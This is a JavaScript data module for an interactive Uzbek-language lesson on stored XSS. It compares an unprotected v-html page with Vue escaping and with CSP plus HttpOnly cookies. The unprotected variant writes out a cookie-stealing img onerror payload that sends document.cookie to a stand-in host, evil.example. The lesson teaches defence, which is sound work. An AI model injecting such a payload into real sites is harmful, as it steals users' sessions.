// Saqlangan XSS: himoyasiz, escape, CSP + HttpOnly
export default {
  title: 'XSS: izohga yozilgan kod boshqaning brauzerida ishlaydi',
  intro: 'Hujumchi oddiy izoh o‘rniga **kod** yozadi. Sayt uni saqlaydi va boshqa foydalanuvchiga ko‘rsatadi. Agar sahifa matnni HTML deb chizsa, kod jabrlanuvchining sessiyasi bilan ishlaydi.',
  facts: [['Turi', 'Saqlangan (stored) XSS'], ['Hujumchi kodi', '`<img src=x onerror="…">`'], ['Nishon', 'Sessiya, shaxsiy ma’lumot, foydalanuvchi nomidan amallar']],
  watch: ['Server qaysi bosqichda xato qildi?', 'CSP ishlaganda kod baribir sahifadami?', '`HttpOnly` nimani himoya qiladi, nimani yo‘q?'],
  nodes: {
    att: { label: 'Hujumchi', sub: 'izoh yozadi', icon: 'bug', x: 11, y: 28, mx: 16, my: 14, c: 'coral' },
    site: { label: 'app.uz', sub: 'API + baza', icon: 'server', x: 47, y: 45, mx: 50, my: 42, c: 'teal' },
    v: { label: 'Jabrlanuvchi', sub: 'kirgan foydalanuvchi', icon: 'browser', x: 86, y: 28, mx: 82, my: 20, c: 'blue' },
    evil: { label: 'evil.example', sub: 'hujumchi serveri', icon: 'cloud', x: 86, y: 80, mx: 78, my: 82, c: 'coral' },
  },
  kinds: { post: ['Yozish', 'amber'], html: ['Sahifa', 'green'], bad: ['Hujum', 'coral'], ok: ['Bloklandi', 'teal'] },
  variants: [
    {
      id: 'bad', label: 'Himoyasiz (v-html)', bad: true,
      steps: [
        { t: 'Zararli izoh', d: 'Hujumchi izoh maydoniga HTML yozadi. `src=x` rasm topilmaydi → `onerror` ishga tushadi → kod bajariladi.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', i: '<img src=x onerror="fetch(…)">', p: [['{"text":"Zo‘r! <img src=x', 'Oddiy matnga o‘xshaydi'], ['onerror=\\"fetch(\'https://evil.example?c=\'+document.cookie)\\">"}', 'Rasm yuklanmaganda ishlaydigan JavaScript']], set: { site: { izoh: '<img onerror…>' } } }] },
        { t: 'Sahifa uni chizadi', d: 'Frontendda `v-html="comment.text"`. Brauzer matnni **HTML sifatida** o‘qiydi — `<img>` haqiqiy rasm bo‘ladi va `onerror` ishlaydi.', m: [{ f: 'site', t: 'v', k: 'html', l: 'sahifa + kod', set: { v: { cookie: 'session=…' } }, mark: { v: 'bad' } }], ask: { q: 'Kod qaysi domen nomidan ishlaydi?', o: ['evil.example', 'app.uz', 'Hech qaysi — sandbox’da'], a: 1, w: 'Aynan shuning uchun XSS xavfli: kod **app.uz ning ichida**, foydalanuvchining barcha huquqlari bilan ishlaydi. CORS ham, SameSite ham yordam bermaydi.' } },
        { t: 'Ma’lumot o‘g‘irlanadi', d: 'Kod cookie’ni o‘qiydi va hujumchiga yuboradi. Yoki foydalanuvchi nomidan API’ni chaqiradi — `HttpOnly` cookie’ni o‘qib bo‘lmasa ham, **so‘rov yuborish** mumkin.', m: [{ f: 'v', t: 'evil', k: 'bad', l: 'session=…', i: 'GET /?c=session%3D…', set: { evil: { sessiya: 'o‘g‘irlandi' } } }] },
      ],
      end: { t: 'Bitta `v-html` — butun sessiya', d: 'Kod foydalanuvchining brauzerida, sayt huquqlari bilan ishladi. Bir vaqtda minglab foydalanuvchiga ta’sir qilishi mumkin.' },
    },
    {
      id: 'escape', label: 'To‘g‘ri: {{ }}',
      steps: [
        { t: 'O‘sha hujum', d: 'Izoh serverga xuddi avvalgidek saqlanadi — bu normal, foydalanuvchi `<` belgisini yozishi mumkin.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', set: { site: { izoh: '<img onerror…>' } } }] },
        { t: 'Vue matn sifatida chizadi', d: '`{{ comment.text }}` matnni **escape** qiladi: `<` → `&lt;`. Brauzer uni teg emas, oddiy belgi deb ko‘radi. Ekranda `<img src=x …>` yozuvi chiqadi, xolos.', mark: { v: 'ok' }, m: [{ f: 'site', t: 'v', k: 'html', l: 'xavfsiz matn', p: [['&lt;img src=x onerror=…&gt;', 'Ekranda aynan yozilganidek ko‘rinadi, bajarilmaydi']], set: { v: { ekran: '<img src=x…>' } } }] },
      ],
      end: { t: 'Standart — xavfsiz', d: 'Vue, React, Nuxt `{{ }}` ni o‘zi escape qiladi. `v-html` faqat ishonchli manbaga, foydalanuvchi matni uchun esa **DOMPurify** bilan tozalab.' },
    },
    {
      id: 'csp', label: 'CSP ham bor',
      steps: [
        { t: 'Kimdir v-html ishlatib yubordi', d: 'Xato bo‘ldi — kod sahifaga tushdi. Lekin serverdan **Content-Security-Policy** headeri kelmoqda.', m: [{ f: 'att', t: 'site', k: 'post', l: 'POST izoh', set: { site: { izoh: '<img onerror…>' } } }, { f: 'site', t: 'v', k: 'html', l: 'sahifa + CSP', p: [["Content-Security-Policy: script-src 'self';", 'Faqat o‘z domenimizdagi skriptlar. Inline `onerror` — taqiqlangan'], ["connect-src 'self' https://api.app.uz", 'fetch faqat shu manzillarga'], ['Set-Cookie: session=…; HttpOnly; Secure; SameSite=Lax', 'JavaScript cookie’ni umuman ko‘rmaydi']] }] },
        { t: 'Brauzer bajarmadi', d: '`onerror` inline skript — CSP uni **bloklaydi** va xatoni hisobot manziliga yuboradi. Ma’lumot ham ketmaydi: `connect-src` begona manzilni taqiqlagan.', mark: { v: 'ok' }, m: [{ f: 'v', t: 'v', k: 'ok', l: 'bloklandi', i: "Refused to execute inline event handler (CSP)" }] },
      ],
      end: { t: 'Qatlamma-qatlam himoya', d: '1) escape/DOMPurify — kod sahifaga tushmasin, 2) CSP — tushsa ham ishlamasin, 3) `HttpOnly` cookie — ishlasa ham sessiyani o‘qiy olmasin. Bittasiga tayanmang.' },
    },
  ],
}
